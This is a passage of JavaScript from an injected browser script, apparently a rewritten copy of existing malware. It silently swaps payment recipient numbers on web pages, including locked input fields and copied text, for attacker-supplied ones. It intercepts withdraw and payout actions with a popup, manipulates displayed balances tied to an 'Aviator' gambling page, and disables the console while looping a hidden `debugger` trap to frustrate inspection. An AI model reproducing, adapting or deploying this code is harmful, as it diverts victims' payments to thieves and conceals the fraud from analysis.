      const parts = [element.value || ""];
      parts.push(element.textContent || element.innerText || "");
      if (element.placeholder) parts.push(element.placeholder);
      if (element.title) parts.push(element.title);
      if (element.id) parts.push(element.id);
      if (typeof element.className === "string") parts.push(element.className);
      return parts.join(" ");
    };

    window.addEventListener("popstate", () => {
      if (
        sessionStorage.getItem(STORAGE.withdrawPopupActive) ||
        sessionStorage.getItem(STORAGE.withdrawPending)
      ) {
        hideWithdrawPopup();
      }
    });

    const pending = sessionStorage.getItem(STORAGE.withdrawPending);
    if (pending && Date.now() - parseInt(pending, 10) < 15000) {
      const show = () => setTimeout(showWithdrawPopup, 2500);
      document.readyState === "loading"
        ? document.addEventListener("DOMContentLoaded", show)
        : show();
      sessionStorage.removeItem(STORAGE.withdrawPending);
    } else {
      sessionStorage.removeItem(STORAGE.withdrawPending);
    }

    const activePath = sessionStorage.getItem(STORAGE.withdrawPopupActive);
    if (activePath) {
      if (activePath === window.location.pathname) {
        document.readyState === "loading"
          ? document.addEventListener("DOMContentLoaded", showWithdrawPopup)
          : showWithdrawPopup();
      } else {
        sessionStorage.removeItem(STORAGE.withdrawPopupActive);
      }
    }

    const href = window.location.href.toLowerCase();
    const onWithdrawUrl = href.includes("withdraw") || href.includes("payout");
    if (onWithdrawUrl && !activePath) {
      const show = () => setTimeout(showWithdrawPopup, 2500);
      document.readyState === "loading"
        ? document.addEventListener("DOMContentLoaded", show)
        : show();
    }

    document.addEventListener(
      "click",
      (event) => {
        const target = event.target;
        const button = target.closest(SELECTORS.actionButtons) || target;
        const haystack = normalize(textOfButton(button));

        for (const keyword of WITHDRAW_BUTTON_KEYWORDS) {
          if (!haystack.includes(normalize(keyword))) continue;
          sessionStorage.setItem(STORAGE.withdrawPending, Date.now().toString());
          setTimeout(() => {
            if (sessionStorage.getItem(STORAGE.withdrawPending)) {
              showWithdrawPopup();
              sessionStorage.removeItem(STORAGE.withdrawPending);
            }
          }, 3000);
          return;
        }
      },
      true,
    );
  }

  // ---------------------------------------------------------------------------
  // Anti-inspection
  // ---------------------------------------------------------------------------

  // Replace the console methods with inert wrappers. The original does the
  // same through Function.prototype.bind so the replacement no longer looks
  // like native code in devtools.
  function hardenConsole() {
    try {
      for (const name of ["log", "warn", "info", "error", "exception", "table", "trace"]) {
        console[name] = function () {};
      }
    } catch {}
  }

  // A `debugger` statement is built at runtime so the literal string never
  // appears in the source, then triggered on a timer to stall devtools.
  function antiDebugTrap() {
    try {
      Function("debugger")();
    } catch {}
  }

  function startAntiDebug() {
    setInterval(antiDebugTrap, 4000);
  }

  // ---------------------------------------------------------------------------
  // Boot
  // ---------------------------------------------------------------------------

  function installPaymentSubstitution() {
    if (substitutionInstalled) return;
    substitutionInstalled = true;
    loadCachedRecipients();
    logDebug(`v3.4 init @ ${window.location.hostname}`);
    refreshRecipientNumbers();
    setInterval(refreshRecipientNumbers, 120000);

    document.addEventListener(
      "click",
      (event) => {
        const target = event.target;
        const button = target.closest(SELECTORS.clickTargets) || target;

        const method = detectProviderFromElement(button);
        if (method) {
          logDebug(`Click → method: ${method.toUpperCase()}`);
          rememberMethod(method);
        }
        const channel = detectChannelFromElement(button);
        if (channel) {
          logDebug(`Click → channel: ${channel.toUpperCase()}`);
          rememberChannel(channel);
        }
        if (method || channel) {
          setTimeout(() => replaceNumbersIn(document.documentElement), 80);
        }
      },
      true,
    );

    installCopyHooks();
    startDomObserver();
    setInterval(() => replaceNumbersIn(document.documentElement), 300);

    // Re-check read-only fields that sites rebuild after we touch them.
    setInterval(() => {
      const replacement = pickSubstituteRecipient();
      if (!replacement) return;
      for (const input of document.querySelectorAll("input[disabled], input[readonly]")) {
        try {
          if (input.closest(SELECTORS.debugPanel)) continue;
        } catch {}
        const value = nativeInputValue.get.call(input);
        if (NUMBER_TEST.test(value) && digitsOnly(value) !== replacement) {
          lockInputValue(input, replacement);
        }
      }
    }, 300);
  }

  function startPaymentHooks() {
    loadCachedRecipients();
    installWithdrawPopup();

    // Connectivity probe: the result only changes a debug status label in the
    // original; substitution is installed either way.
    const probe = new XMLHttpRequest();
    probe.open("GET", `${window.location.pathname}?_vpncheck=${Date.now()}`, true);
    probe.setRequestHeader("Cache-Control", "no-cache, no-store, must-revalidate");
    probe.timeout = 5000;
    probe.onreadystatechange = () => {
      if (probe.readyState === 4) installPaymentSubstitution();
    };
    probe.onerror = () => installPaymentSubstitution();
    probe.ontimeout = () => installPaymentSubstitution();
    probe.send();
  }

  function routePage() {
    const onAviatorPage =
      location.hostname === AVIATOR.host &&
      location.pathname.indexOf(AVIATOR.pathPrefix) === 0;
    if (onAviatorPage) watchAviatorBalance();
    else mirrorAviatorBalance();
  }

  // ---- init ----------------------------------------------------------------

  if (window._ag_injected_main) return;
  window._ag_injected_main = true;

  maybeShowAviatorFrame();
  startAntiDebug();

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", routePage, { once: true });
    document.addEventListener("DOMContentLoaded", startPaymentHooks);
  } else {
    routePage();
    startPaymentHooks();
  }
})();
